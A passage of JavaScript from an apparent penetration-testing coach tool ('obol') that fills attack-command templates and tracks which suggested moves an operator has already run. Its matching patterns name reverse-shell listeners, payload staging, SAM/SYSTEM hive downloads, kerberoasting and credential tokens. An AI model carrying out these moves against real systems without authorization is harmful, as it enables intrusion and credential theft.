      // thread the action so the loot glue can resolve {{userlist}}/{{hashfile}} for THIS move, then
      // rewrite to the operator's synced box (invocation + wordlist paths) - a no-op until they sync.
      filled: finalFilled,
      fillTmpl: fillTmpl,
      defaultedTokens: defaultedTokens,
      defaultValues: defaultValues,
      unwrappedFilled: unwrappedFilled,
      wrappedFilled: wrappedFilled,
      socksAvailable: socksAvailable,
      socksWrapped: socksWrapped,
      edbPatchSummary: edbPatchSummary,
      webTargetSummary: webTargetSummary,
      blocked: errors.length > 0, errors: errors,
    };
    if (frameCache && frameCacheKey) frameCache[frameCacheKey] = resObj;
    return resObj;
  }

  // All variants of an action, filled - for the coach to show "many commands".
  function fillAll(action, facts, opts) {
    var commands = (action.commands && action.commands.length) ? action.commands : [{ run: action.command, tool: action.tool }];
    return commands.map(function (c, i) { return fillCommand(action, facts, opts, i); });
  }

  // The distinctive ACTION tokens of a command - the verbs/subcommands that say WHAT it does, with the
  // tool name, flags, param values (target/domain/user/secret/…), paths, numbers and shell scaffolding
  // stripped out. Two commands with the same action tokens are "the same move" regardless of which host or
  // credential filled them, so this is how obol tells that a suggested command is one you already ran.
  // Long flags that only say WHERE/HOW to connect, not what the move does - dropped so `--host`/`--dc-ip`
  // don't drown out the real action, and so a run with `--detail` matches one without it.
  var _PLUMBING_FLAGS = { host: 1, 'dc-ip': 1, 'dc-host': 1, dns: 1, domain: 1, port: 1, timeout: 1, detail: 1,
    json: 1, threads: 1, jitter: 1, nameserver: 1, 'no-pass': 1, gc: 1, 'min-rate': 1 };
  // Bare words that are shell scaffolding or output plumbing, never an action.
  var _NOISE_WORDS = { 'for': 1, 'in': 1, 'do': 1, 'done': 1, 'then': 1, 'fi': 1, 'else': 1, 'echo': 1,
    'sudo': 1, 'while': 1, 'tee': 1, 'cat': 1 };
  // Short flags that DEFINE the action and must be kept - `-x`/`-X` (execute a command) is the whole
  // difference between `nxc smb …` (validate the credential) and `nxc smb … -x '<cmd>'` (run a command),
  // so dropping it made running the validator wrongly mark the exec command as already run.
  var _ACTION_SHORT_FLAGS = { x: 1, q: 1 };
  function _actionSig(cmd, params) {
    // Process the WHOLE pipeline (do NOT stop at the first pipe): the transform after a `|` - awk / grep /
    // sort in a HANDOFF - is exactly what distinguishes `nxc … --users | tee` from `… | awk | grep | sort`,
    // so two commands that share a prefix but differ downstream must NOT collapse to the same signature.
    var toks = String(cmd || '').trim().split(/\s+/);
    var vals = {};
    ['target', 'domain', 'username', 'user', 'password', 'nthash', 'lhost', 'lport', 'rhost'].forEach(function (k) {
      var v = params && params[k]; if (v) vals[String(v).toLowerCase()] = 1;
    });
    var out = {};
    // Include the leading tool token too (i=0): the tool IS distinctive - `certipy find` and
    // `sccmhunter find` share the `find` subcommand but are NOT the same move, so dropping the tool made
    // one wrongly match the other. Shell keywords (`for`/`while`/`sudo`) fall out via the noise filter.
    for (var i = 0; i < toks.length; i++) {
      var raw = toks[i];
      if (/^(?:\||\|\||&&|;|>|>>|<)$/.test(raw)) continue;        // shell operators
      var t = raw.replace(/\\(["'])/g, '$1').replace(/^["']+|["';]+$/g, ''); // unescape & strip surrounding quotes
      if (!t || t.indexOf('{{') >= 0) continue;                   // empty, or an unfilled template value slot
      if (i === 0 && /^\.?[\/\\][A-Za-z0-9_.-]+$/.test(t)) t = t.replace(/^\.?[\/\\]/, '');

      if (t.charAt(0) === '-') {
        if (t.charAt(1) === '-' && t.length > 3) {                // long flag: keep action ones (--users), drop plumbing
          var lf = t.replace(/^--/, '').toLowerCase();
          if (!vals[lf] && !_PLUMBING_FLAGS[lf]) out[lf] = 1;
        } else {                                                  // short flag or single-dash long PS/nmap flag (-UseBasicParsing, -OutFile)
          var sf = t.replace(/^-+/, '').toLowerCase();
          if (_ACTION_SHORT_FLAGS[sf] || (t.length > 3 && !vals[sf] && !_PLUMBING_FLAGS[sf])) out[sf] = 1;
        }
        continue;
      }
      if (/[\/\\]/.test(t)) {
        var binBaseM = /[\/\\]([A-Za-z0-9_.-]+\.(?:exe|dll|ps1|bat|cmd|sh|py))$/i.exec(t);
        if (binBaseM) {
          var binLow = binBaseM[1].toLowerCase();
          if (!vals[binLow] && !_NOISE_WORDS[binLow]) out[binLow] = 1;
        }
      }
      var lt = t.toLowerCase();
      if (vals[lt] || _NOISE_WORDS[lt]) continue;                 // param value or shell/plumbing word
      if (/^\d+$/.test(t) || /^\d{1,3}(?:\.\d{1,3}){3}$/.test(t)) continue; // number or IP
      if (/[\/@\\=]/.test(t) || t.indexOf('$') >= 0) continue;    // path/email/kv or shell var ($g)
      if (lt.length < 2) continue;
      out[lt] = 1;
    }
    return out;
  }
  var _actSigCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
  function _paramsSigKey(params) {
    if (!params) return '';
    return [
      params.target || '', params.domain || '', params.username || '', params.user || '',
      params.password || '', params.nthash || '', params.lhost || '', params.lport || '', params.rhost || ''
    ].join('\x00').toLowerCase();
  }
  function _actMatchesTarget(act, tgt) {
    if (!tgt || !act) return true;
    var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
    if (!actTgt || actTgt === tgt) return true;
    var cmdStr = String(act.command || act.dispatch || '');
    if (cmdStr.indexOf(tgt) >= 0) return true;
    return false;
  }
  function _activitySigs(activities, params, target) {
    if (!Array.isArray(activities) || !activities.length) return [];
    var pKey = _paramsSigKey(params) + '\x00' + String(target || '').toLowerCase();
    var hit = _actSigCache ? _actSigCache.get(activities) : null;
    if (hit && hit.pKey === pKey && hit.refs.length === activities.length) {
      var same = true;
      for (var c = 0; c < activities.length; c++) {
        var cur = activities[c] || {};
        if (hit.refs[c] !== activities[c] || hit.cmds[c] !== (cur.command || '') || hit.disps[c] !== (cur.dispatch || '')) {
          same = false;
          break;
        }
      }
      if (same) return hit.sigs;
    }
    var sigs = [], refs = new Array(activities.length), cmds = new Array(activities.length), disps = new Array(activities.length);
    for (var a = 0; a < activities.length; a++) {
      var act = activities[a] || {};
      refs[a] = activities[a];
      cmds[a] = act.command || '';
      disps[a] = act.dispatch || '';
      if (target && !_actMatchesTarget(act, target)) continue;
      // Match the honest command OR the recovered dispatch label, an ATTACHED dump has no typed command,
      // so obol's recovered routing signature is the only record of what actually ran.
      if (act.command) sigs.push(_actionSig(act.command, params));
      if (act.dispatch && act.dispatch !== act.command) sigs.push(_actionSig(act.dispatch, params));
      if (Array.isArray(act.sequenceCommands)) {
        for (var s = 0; s < act.sequenceCommands.length; s++) {
          if (act.sequenceCommands[s]) sigs.push(_actionSig(act.sequenceCommands[s], params));
        }
      }
    }
    if (_actSigCache) {
      _actSigCache.set(activities, { pKey: pKey, refs: refs, cmds: cmds, disps: disps, sigs: sigs });
    }
    return sigs;
  }

  // Has a command with these same action tokens already been run (is it in the activity ledger)? Used by
  // the coach to demote a suggested variant you have already executed, so it stops re-offering it.
  function commandWasRun(filledCmd, activities, params, target, curEpoch) {
    if (!filledCmd || !Array.isArray(activities) || !activities.length) return false;
    var curIsAdminTier = !!(curEpoch && /\badmin\b|\bsystem\b|\broot\b/i.test(String(curEpoch)));
    if (/\bwhoami\b/i.test(filledCmd) && /\b(?:ipconfig|ifconfig|ip\s+-4)\b/i.test(filledCmd) && /\b(?:type|cat|find)\b/i.test(filledCmd)) {
      var cfProof = _canonCmd(filledCmd);
      for (var pi = 0; pi < activities.length; pi++) {
        var pact = activities[pi] || {};
        if (target && !_actMatchesTarget(pact, target)) continue;
        if (curIsAdminTier && pact.epoch && !/\badmin\b|\bsystem\b|\broot\b/i.test(String(pact.epoch))) continue;
        if (pact.command && _canonCmd(pact.command) === cfProof) return true;
      }
      return false;
    }
    var sig = _actionSig(filledCmd, params), keys = Object.keys(sig);
    // Only DISTINCTIVE commands are confidently "already run": a verb+object enumeration or grant has 3+
    // action tokens (`bloodyad get writable`, `nxc ldap --users`, `bloodyad add dcsync`). A generic
    // tool+mode invocation, `nxc smb` (validate), `evil-winrm`, `impacket-psexec`, `certipy find`, is a
    // re-runnable check/shell that recurs across many moves; marking it run is high-confusion, low-value,
    // and is exactly what wrongly flagged an UNRUN `nxc smb` as ran. Bias to under-marking: re-suggesting
    // a command is a mild annoyance, wrongly hiding one you still need is the failure that keeps biting.
    if (keys.length < 3) return false;
    var sigs = _activitySigs(activities, params, target);
    for (var i = 0; i < sigs.length; i++) {
      var asig = sigs[i], match = true;
      for (var k = 0; k < keys.length; k++) {
        if (!asig[keys[k]]) { match = false; break; }
      }
      if (match) return true;
    }
    return false;
  }

  function _isFailedStepperActivity(act) {
    if (!act) return false;
    var okKind = act.outcome && act.outcome.kind;
    if (okKind === 'environment-error' || okKind === 'parser-error' || okKind === 'rejected' || okKind === 'authorization-denied') return true;
    var cmdStr = String(act.command || act.dispatch || '');
    var outStr = String(act.output || act.stdout || '');
    var isAgentCheck = /\bagent(?:\.exe)?\b[^\r\n]*-connect\b|\btasklist\b[^\r\n]*\bagent\.exe\b|\bGet-Process\s+agent\b/i.test(cmdStr);
    if (isAgentCheck) {
      var hasAgentLive = /\bagent\.exe\s+\d+\b|\bAgent joined\b|\bHandles\s+NPM\(K\)\s+PM\(K\)\s+WS\(K\)[\s\S]{0,400}?\bagent\b/i.test(outStr);
      var hasNoTasks = /\bINFO:\s*No tasks are running\b|\bCannot find a process with the name\s+["']?agent["']?/i.test(outStr);
      if (hasNoTasks && !hasAgentLive) return true;
    }
    return false;
  }

  function commandRanExactOrSig(filledCmd, activities, params, target) {
    if (!filledCmd || !Array.isArray(activities) || !activities.length) return false;
    var cf = _canonCmd(filledCmd);
    var isLigoloProxyStep = /\bligolo-proxy\s+-selfcert\b/i.test(filledCmd);
    var uploadMatch = /^upload\s+[^\r\n]*?[\/\\]([a-z0-9_.-]+\.(?:exe|ps1|sh|bin|elf)|agent|chisel|linpeas\.sh|pspy64)\s*$/i.exec(String(filledCmd).trim());
    var uploadFile = uploadMatch ? uploadMatch[1] : '';
    var downloadMatch = /^download\s+(?:[^\r\n]*?[\/\\])?(SAM|SYSTEM|SECURITY)\s*$/i.exec(String(filledCmd).trim());
    var downloadFile = downloadMatch ? downloadMatch[1] : '';
    var isGetProcAgent = /\bGet-Process\s+agent\b/i.test(filledCmd);
    var isSmbAgentStage = /\bnxc\s+smb\b[^\r\n]*--put-file\b/i.test(filledCmd) && /\bagent\.exe\b[^\r\n]*-connect\b/i.test(filledCmd);
    var isSshAgentStage = /\bscp\b[^\r\n]*\bagent\b/i.test(filledCmd) && /\bssh\b[^\r\n]*\/tmp\/agent\b[^\r\n]*-connect\b/i.test(filledCmd);
    var httpServMatch = /\bpython3?\s+-m\s+http\.server(?:\s+(\d+))?(?:[^\r\n]*?(?:--directory|-d)\s+([^\s'"]+))?/i.exec(filledCmd);
    var httpServPort = httpServMatch ? (httpServMatch[1] || '8000') : '';
    var httpServDir = httpServMatch && httpServMatch[2] ? httpServMatch[2] : '';
    var nonFailedActs = [];
    if (cf) {
      for (var i = 0; i < activities.length; i++) {
        var act = activities[i] || {};
        if (_isFailedStepperActivity(act)) continue;
        nonFailedActs.push(act);
        var actOutOnlyRaw = String(act.output || act.stdout || '');
        var actBlob = (act.command || '') + '\n' + (act.dispatch || '') + '\n' + actOutOnlyRaw;
        var hasChiselSig = /\bchisel\b|server:\s*(?:Reverse tunnell?ing|Fingerprint|Listening on)/i.test(actBlob);
        var hasLigoloListenSig = /\bligolo-ng\s*>>|\bINFO?\[\d+\]\s*Listening on (?:0\.0\.0\.0|\[::\]|\*)?:\d+|\bAgent joined\b/i.test(actOutOnlyRaw)
          || (!hasChiselSig && /\bligolo\b/i.test(actBlob) && /Listening on (?:0\.0\.0\.0|\[::\]|\*)?:\d+/i.test(actOutOnlyRaw));
        if (isLigoloProxyStep && (/\bligolo-proxy\s+-selfcert\b/i.test(actBlob) || hasLigoloListenSig)) {
          return true;
        }
        if (target && !_actMatchesTarget(act, target)) continue;
        if (httpServMatch) {
          var actCmdOnly = (act.command || '') + ' ' + (act.dispatch || '');
          var actOutOnly = actOutOnlyRaw;
          var actDirM = /(?:--directory|-d)\s+([^\s'"]+)/i.exec(actCmdOnly);
          var actDirVal = actDirM ? actDirM[1] : '';
          var dirCompatible = !httpServDir || !actDirVal || actDirVal === httpServDir;
          var hasServingLine = new RegExp('Serving\\s+HTTP\\s+on\\s+\\S+\\s+port\\s+' + httpServPort + '\\b', 'i').test(actOutOnly);
          if (dirCompatible && ((httpServDir && actCmdOnly.indexOf(httpServDir) >= 0) || hasServingLine)) {
            return true;
          }
        }
        if (act.command && (_canonCmd(act.command) === cf || _canonAttackerPorts(act.command, params) === _canonAttackerPorts(filledCmd, params))) return true;
        if (act.dispatch && (_canonCmd(act.dispatch) === cf || _canonAttackerPorts(act.dispatch, params) === _canonAttackerPorts(filledCmd, params))) return true;
        if (uploadFile) {
          var upRe = new RegExp('\\bupload\\s+[^\\r\\n]*\\b' + uploadFile.replace(/\./g, '\\.') + '\\b', 'i');
          if (upRe.test(actBlob)) return true;
        }
        if (downloadFile) {
          var dlRe = new RegExp('(?:\\bdownload\\s+(?:[^\\r\\n]*?[\\/\\\\])?' + downloadFile + '\\b|Downloading\\s+[^\\r\\n]*?[\\/\\\\]' + downloadFile + '\\s+to\\b)', 'i');
          if (dlRe.test(actBlob)) return true;
        }
        if (isGetProcAgent && !/\bCannot find a process with the name\s+["']?agent["']?/i.test(actOutOnlyRaw)
          && (/\bGet-Process\s+agent\b/i.test(actBlob) || /\bHandles\s+NPM\(K\)\s+PM\(K\)\s+WS\(K\)[\s\S]{0,400}?\bagent\b/i.test(actOutOnlyRaw))) {
          return true;
        }
        if (isSmbAgentStage) {
          var smbOut = actOutOnlyRaw;
          var hasAgentTask = /\bagent\.exe\s+\d+\s+/i.test(smbOut) || /\bAgent joined\b/i.test(smbOut);
          var hasNoAgentTask = /\bINFO:\s*No tasks are running\b|\bCannot find a process with the name\s+["']?agent["']?/i.test(smbOut);
          var hasPutAndExec = !hasNoAgentTask
            && /\b--put-file\b[^\r\n]*\bagent\.exe\b/i.test(actBlob)
            && /\[\+\]\s*Executed command via\b/i.test(smbOut)
            && !/\[-\]\s*Error executing/i.test(smbOut);
          if (hasAgentTask || hasPutAndExec) return true;
        }
        if (isSshAgentStage) {
          var sshOut = actOutOnlyRaw;
          if (/\bAgent joined\b/i.test(sshOut) || (/\/tmp\/agent\b/i.test(sshOut) && /\b-connect\b/i.test(sshOut) && !/No such file|Permission denied/i.test(sshOut))) {
            return true;
          }
        }
        if (Array.isArray(act.sequenceCommands)) {
          for (var j = 0; j < act.sequenceCommands.length; j++) {
            if (_canonCmd(act.sequenceCommands[j]) === cf) return true;
          }
        }
      }
    } else {
      nonFailedActs = activities.filter(function (a) { return !_isFailedStepperActivity(a); });
    }
    return nonFailedActs.length ? commandWasRun(filledCmd, nonFailedActs, params, target) : false;
  }

  // Which {{tokens}} in a template are still unfilled (dependencies the operator must supply).
  function unfilledTokens(filledText) {
    var out = [], re = /\{\{([a-zA-Z0-9_]+)(?:\|[^{}]*)?\}\}/g, m;
    while ((m = re.exec(filledText)) !== null) { if (out.indexOf(m[1]) === -1) out.push(m[1]); }
    return out;
  }

  var EARNED_TOKENS = {
    domain: 1, basedn: 1, dc: 1, dc_netbios: 1, dc_account: 1, dc_fqdn: 1, spn_host: 1, victim_fqdn: 1, target_computer: 1,
    user: 1, password: 1, nthash: 1, ntlm_hashes_space: 1, userlist: 1, hashfile: 1, hash: 1,
    domain_sid: 1, forest_root_sid: 1, extra_sid: 1, user_sid: 1, target_sam: 1, group: 1, abuse_groups_quoted: 1,
    ca_name: 1, template: 1, pfx: 1, cert_file: 1, gmsa_account: 1, gpo_id: 1,
    masterkey_file: 1, credential_blob: 1, blob: 1,
    nmap_ports: 1, krbtgt_hash: 1, krbtgt_aes256: 1, dahash: 1, dauser: 1,
    flag_path_local: 1, flag_smb_path_local: 1, flag_path_root: 1, share: 1, cpassword: 1,
    edb_id: 1, edb_file: 1, edb_path: 1,
    custom_bin: 1, custom_bin_posix: 1, custom_bin_dir: 1, custom_bin_name: 1, suid_bin: 1, suid_binary: 1, hijack_name: 1, hijack_cmd: 1, relative_cmd: 1, binary: 1,
    source_path: 1, app_base_path: 1,
    ssh_key_path: 1, ssh_user: 1, keyfile: 1, key_file: 1, encrypted_file: 1,
    reuse_user: 1, reuse_secret: 1, all_web_origins: 1,
    archive: 1, archive_dir: 1, artifact_file: 1, artifact_url: 1, backup_archive: 1, db_file: 1, kdbx_file: 1, kdbx_file_base: 1, dump_file: 1, vhd_path: 1, path: 1, file_path: 1,
    service: 1, service_binary: 1, perm_mode: 1, registry_key: 1, unquoted_binary: 1, writable_dir: 1, task_name: 1, task_target: 1,
    dll_name: 1, dll_path: 1, clsid: 1, pipe_name: 1, unit: 1, unit_path: 1, socket_path: 1,
    script_path: 1, script_dir: 1, script_name: 1, lsass_pid: 1, root_device: 1, suid_root_shell: 1, staged_b64: 1,
    hostname: 1, installer_url: 1, internal_host: 1, neighbor_hosts: 1, pivot_subnet: 1, relay_target: 1,
    listener_port: 1, local_port: 1, jdwp_port: 1, port: 1, service_port: 1, ps_revshell_b64: 1,
    export: 1, core: 1,
    doas_user: 1, doas_cmd: 1, sudo_third_party_path: 1, sudo_third_party_bin: 1,
    sudo_auth_b64: 1, sudo_password: 1, sudo_user: 1, sudo_command: 1, gtfobins_sudo: 1, gtfobins_suid: 1,
    switch_candidates_b64: 1, switch_password: 1, switch_user: 1, switch_users: 1,
    access_key: 1, secret_key: 1, bearer: 1, token: 1, secret: 1, masterkey_hex: 1, viewstate: 1, vnc_hex: 1, vnc_hex_or_file: 1, vnc_hex_pass: 1,
    resource_group: 1, vm_name: 1, instance: 1, project: 1,
    root_script: 1, root_script_dir: 1, ref_file: 1, ref_file_dir: 1, endpoint_path: 1, endpoint_param: 1, endpoint_method: 1
  };

  function _normCmd(s) {
    return String(s || '').trim().replace(/\s+/g, ' ');
  }

  function primaryBinary(cmdStr) {
    var m = String(cmdStr || '').trim().match(/^(?:sudo\s+)?(\S+)/);
    return m ? m[1].replace(/^.*[\\/]/, '') : '';
  }

  function _canonCmd(s) {
    return _normCmd(s)
      .replace(/^\S+/, function (t) { return t.toLowerCase(); })
      .replace(/\s*\|\s*tee\s+\S+\s*$/i, '')
      .replace(/'([A-Za-z0-9_@%+=:,./-]+)'/g, '$1')
      .replace(/"([A-Za-z0-9_@%+=:,./-]+)"/g, '$1')
      .replace(/\s+--detail\b/g, '');
  }

  function _canonAttackerPorts(s, params) {
    var out = _canonCmd(s)
      .replace(/\bsudo\s+(?=(?:python3?|py)\s+-m\s+http\.server\b|(?:rlwrap\s+)?(?:nc|ncat)\b)/gi, '')
      .replace(/(\bhttp\.server\s+)\d{2,5}\b/gi, '$1<P>')
      .replace(/((?:--lport|-lport|LPORT)\s*[= ]\s*)\d{2,5}\b/gi, '$1<P>')
      .replace(/(\b(?:nc|ncat)\s+-(?:lvnp|lnvp|nlvp|lp)\s+)\d{2,5}\b/gi, '$1<P>')
      .replace(/(-lAddr\s+\S+:)\d{2,5}\b/gi, '$1<P>');
    var lh = params && params.lhost ? String(params.lhost).trim() : '';
    if (lh && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(lh)) {
      var escLh = lh.replace(/\./g, '\\.');
      out = out
        .replace(new RegExp('(https?://' + escLh + ')(?::\\d{2,5})?(?=/)', 'gi'), '$1:<P>')
        .replace(new RegExp('(' + escLh + '[/: ])\\d{2,5}\\b', 'g'), '$1<P>');
    }
    return out;
  }

  function _privEpoch(e, ignoreCredList) {
    if (!e) return '';
    var s = String(e).replace(/(?:^|\|)h:[^|]*/g, '');
    if (ignoreCredList) s = s.replace(/(?:^|\|)cred:[^|]*/g, '');
    return s.replace(/^\|+|\|+$/g, '') || 'anon';
  }

  function _multiCredLoopCoversCtx(actCmd, curCtx) {
    if (!actCmd || !/\bfor\s+__c\s+in\b/.test(actCmd) || !curCtx) return false;
    var u = String((curCtx.credential && (curCtx.credential.user || curCtx.credential.username)) || curCtx.principal || '').trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
    if (!u) return false;
    var head = String(actCmd).split(/;\s*do\b/)[0].toLowerCase();
    return head.indexOf("'" + u + ':') >= 0 || head.indexOf('"' + u + ':') >= 0 || head.indexOf(' ' + u + ':') >= 0;
  }

  function _findDegradedNmapStateForTarget(actsList, target, ctxOpt) {
    var degFact = null;
    if (ctxOpt && ctxOpt.facts && ctxOpt.facts.values) {
      degFact = ctxOpt.facts.values('scan.nmap.degraded')[0] || null;
    } else if (target && root.OBOL && root.OBOL.store && typeof root.OBOL.store.factSetForTarget === 'function') {
      var tFs = root.OBOL.store.factSetForTarget(target);
      if (tFs && tFs.values) degFact = tFs.values('scan.nmap.degraded')[0] || null;
    }
    if (!degFact) return null;
    var degQuickRecovered = !!degFact.quickRecovered;
    var degAt = Number(degFact.degradedAt || 0) || 0;
    var degIdx = -1;
    var fullActs = (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active() && Array.isArray(root.OBOL.store.active().activities))
      ? root.OBOL.store.active().activities
      : (Array.isArray(actsList) ? actsList : []);
    for (var di = 0; di < fullActs.length; di++) {
      var da = fullActs[di];
      if (!da) continue;
      var daTgt = da.target || (/^host:/.test(da.scope || '') ? da.scope.slice(5) : '');
      var daOut = String(da.output || da.stdout || '');
      var daCmd = String(da.command || da.dispatch || '');
      if (target && daTgt && daTgt !== target && daOut.indexOf(target) < 0 && daCmd.indexOf(target) < 0) continue;
      if (Array.isArray(da.produced) && da.produced.indexOf('scan.nmap.degraded') >= 0) {
        degIdx = di;
        break;
      }
      if (degFact.reason === 'omitted-with-open-flag' && /\bnmap\b/i.test(daCmd) && /(?:^|\s)--open\b/i.test(daCmd) && target && daCmd.indexOf(target) >= 0 && daOut.indexOf(target) < 0) {
        degIdx = di;
        break;
      }
      if (/\bnmap\b/i.test(daCmd) && /(?:^|\s)-s[A-Za-z]*[VvCc]|\s-A\b/i.test(daCmd) && target && daOut.indexOf(target) >= 0) {
        var chunks = daOut.split(/(?=^\s*Nmap scan report for\s+)/im);
        if (chunks.some(function (c) { return c.indexOf(target) >= 0 && !/^[ \t]*\d{1,5}\/(?:tcp|udp)[ \t]+open(?:\|\S+)?\b/im.test(c); })) {
          degIdx = di;
          break;
        }
      }
    }
    return { quickRecovered: degQuickRecovered, degAt: degAt, degIdx: degIdx, fullActs: fullActs };
  }

  function _isActAtOrBeforeDegraded(act, actLocalIdx, degState, actionId) {
    if (!degState || !act) return false;
    if (!(actionId === 'nmap-version-scripts' || (actionId === 'nmap-fast-open-ports' && !degState.quickRecovered))) return false;
    if (degState.degIdx >= 0 && Array.isArray(degState.fullActs)) {
      var fullIdx = degState.fullActs.indexOf(act);
      if (fullIdx >= 0) return fullIdx >= degState.degIdx;
      if (degState.fullActs.indexOf === undefined && actLocalIdx >= 0) return actLocalIdx >= degState.degIdx;
    }
    var aAt = Number(act.at || act.created_at || 0);
    if (degState.degAt > 0 && aAt > 0) return aAt <= degState.degAt;
    return true;
  }

  var _actCompCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
  function _cachedActCompletion(act, outStr, cmdStr) {
    if (!OBOL || !OBOL.outcomes || !OBOL.outcomes.completion) return null;
    var o = outStr !== undefined ? String(outStr) : String((act && (act.output || act.stdout)) || '');
    var c = cmdStr !== undefined ? String(cmdStr) : String((act && (act.command || act.dispatch)) || '');
    if (_actCompCache && act && typeof act === 'object') {
      var hit = _actCompCache.get(act);
      if (hit && hit.len === o.length && hit.cmd === c) return hit.res;
      var res = OBOL.outcomes.completion(o, c);
      _actCompCache.set(act, { len: o.length, cmd: c, res: res || null });
      return res;
    }
    return OBOL.outcomes.completion(o, c);
  }

  function commandTriedInEpoch(action, cmdObj, filledStr, activities, epoch, target, resolvedContext) {
    if (!action || !cmdObj || !Array.isArray(activities) || !activities.length) return false;
    var degStateCmd = (action.id === 'nmap-version-scripts' || action.id === 'nmap-fast-open-ports')
      ? _findDegradedNmapStateForTarget(activities, target, resolvedContext)
      : null;
    var rawRun = _normCmd(cmdObj.run);
    var filledCmd = _normCmd(filledStr);
    var canonFilled = _canonCmd(filledCmd || rawRun);
    var privEp = _privEpoch(epoch);
    var isDistinctive = Object.keys(_actionSig(rawRun, {})).length >= 3;
    var cmdTool = String(cmdObj.tool || primaryBinary(rawRun) || '').toLowerCase().replace(/\.(py|exe)$/, '');
    var sameToolCount = 0;
    var cmds = action.commands || [];
    if (cmdTool) {
      for (var c = 0; c < cmds.length; c++) {
        var ct = String(cmds[c].tool || primaryBinary(cmds[c].run) || '').toLowerCase().replace(/\.(py|exe)$/, '');
        if (ct === cmdTool) sameToolCount++;
      }
    }
    var isFlagHuntSession = (action.id === 'flag-hunt-windows' || action.id === 'flag-hunt-root-windows') && cmdTool === 'evil-winrm';
    var currentContext = resolvedContext;
    if (!currentContext && action.resolvedContext && action.resolvedContext.target === target) currentContext = action.resolvedContext.facts.forAction(action, cmdObj)._resolvedContext;
    if (!currentContext && OBOL.context && OBOL.store && OBOL.store.active) currentContext = OBOL.context.resolve({engagement:OBOL.store.active(),target:target,command:filledStr || rawRun,actionId:action.id,locus:OBOL.pack && OBOL.pack.commandExecutionLocus ? OBOL.pack.commandExecutionLocus(cmdObj) : 'remote'});
    var isOnHostFlagSweepCmd = !!(action && (action.id === 'flag-hunt-windows' || action.id === 'flag-hunt-linux')
      && ((OBOL && OBOL.pack && OBOL.pack.commandExecutionLocus && OBOL.pack.commandExecutionLocus(cmdObj) === 'onhost') || cmdTool === 'evil-winrm' || cmdTool === 'ssh')
      && (cmdTool === 'evil-winrm' || cmdTool === 'ssh' || (/(?:local|user|proof|root)\.txt|\*local\*|\*user\*|\*proof\*|\*root\*|flag_names_|flag_inames_/i.test(rawRun) && !/\{\{flag_path_/.test(rawRun))));
    var isSpnRoastCmd = !!(action && action.id === 'kerberoast'
      && /--kerberoasting\b|GetUserSPNs|Rubeus.*kerberoast/i.test(rawRun)
      && !/-no-preauth\b/i.test(rawRun));
    for (var a = 0; a < activities.length; a++) {
      var act = activities[a];
      if (!act) continue;
      if (degStateCmd && _isActAtOrBeforeDegraded(act, a, degStateCmd, action.id)) continue;
      var sameAction = (act.action_id || act.actionId) === action.id;
      if (!sameAction && !isDistinctive && !isOnHostFlagSweepCmd && !isSpnRoastCmd) continue;
      var actTarget = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (target && actTarget !== target) continue;
      if (isSpnRoastCmd) {
        var spnCmdRaw = String(act.command || act.dispatch || '');
        var spnOutRaw = String(act.output || act.stdout || '');
        var spnProdTgs = Array.isArray(act.produced) && act.produced.indexOf('hash.tgs') >= 0;
        if (/--kerberoasting\b|GetUserSPNs|Rubeus.*kerberoast/i.test(spnCmdRaw)
            && !spnProdTgs
            && /Total of records returned\s+0\b|No entries found|No SPNs found/i.test(spnOutRaw)) {
          return true;
        }
      }
      if (isOnHostFlagSweepCmd) {
        var actCmdRaw = String(act.command || act.dispatch || '');
        var actOutRaw = String(act.output || act.stdout || '');
        var hasInSessionSweepInOut = /\*user\*\.txt|\*local\*\.txt|for\s+%n\s+in\s+\(local\.txt\s+user\.txt\)|\[!\]\s*No readable local\.txt|Get-ChildItem\s+-Path\s+C:\\Users[^\r\n]*(?:local|user)\.txt|dir\s+\/b\s+\/s\s+\/a-d\s+C:\\Users|find\s+\/\s+-xdev[^\r\n]*(?:user|local)\.txt/i.test(actOutRaw);
        var actWasFlagSweep = hasInSessionSweepInOut || (/(?:local|user)\*?\.txt|\*(?:local|user)\*/i.test(actCmdRaw)
          && /(?:get-childitem|\bgci\b|dir\s+\/b|find\s+\/)/i.test(actCmdRaw)
          && !/\b(?:nxc|netexec|crackmapexec|cme|smbclient|smbmap|evil-winrm|xfreerdp|impacket-|ssh|sshpass)\b/i.test(actCmdRaw));
        var actProducedFlag = Array.isArray(act.produced) && act.produced.some(function (k) { return /^(?:objective\.(?:local_flag|flag_located_local|flag$))/.test(String(k || '')); });
        var actWasSyntaxErr = (!hasInSessionSweepInOut && !!(act.outcome && act.outcome.kind === 'environment-error'))
          || (!hasInSessionSweepInOut && /\bParserError\b|is not recognized as the name of a cmdlet/i.test(actOutRaw));
        if (actWasFlagSweep && !actProducedFlag && !actWasSyntaxErr) {
          var isAdminEpoch = /\badmin\b|\bsystem\b|\broot\b/i.test(privEp);
          var actWasAdminEpoch = /\badmin\b|\bsystem\b|\broot\b/i.test(String(act.epoch || ''));
          if (!isAdminEpoch || actWasAdminEpoch) return true;
        }
      }
      var previousContext = act.context || (act.outcome && act.outcome.context);
      var hasCtxMatch = !!(currentContext && previousContext);
      if (privEp && act.epoch && _privEpoch(act.epoch, hasCtxMatch) !== _privEpoch(epoch, hasCtxMatch)) continue;
      var actIsDegNmap = Array.isArray(act.produced) && act.produced.indexOf('scan.nmap.degraded') >= 0 && act.produced.indexOf('ports.open') < 0 && act.produced.indexOf('scan.nmap.version') < 0;
      if (act.outcome && !act.outcome.retireCommand) {
        if (!actIsDegNmap && OBOL && OBOL.outcomes && OBOL.outcomes.completion) {
          var comp = _cachedActCompletion(act);
          if (comp && comp.complete && ((act.outcome.kind === 'success' && /(?:^|\s)--host\b/i.test(act.command || '')) || comp.negative)) {
            act.outcome.conclusive = true;
            act.outcome.retireCommand = true;
          }
        }
        if (!act.outcome.retireCommand) continue;
      }
      if (currentContext) {
        if (!previousContext) continue;
        var prevCredId = previousContext.credentialId || null;
        var curCredId = currentContext.credentialId || null;
        var loopCovers = _multiCredLoopCoversCtx(act.command || act.dispatch, currentContext);
        var prevPrin = String(previousContext.principal || '').trim().replace(/^.*\\/, '').split('@')[0].toLowerCase();
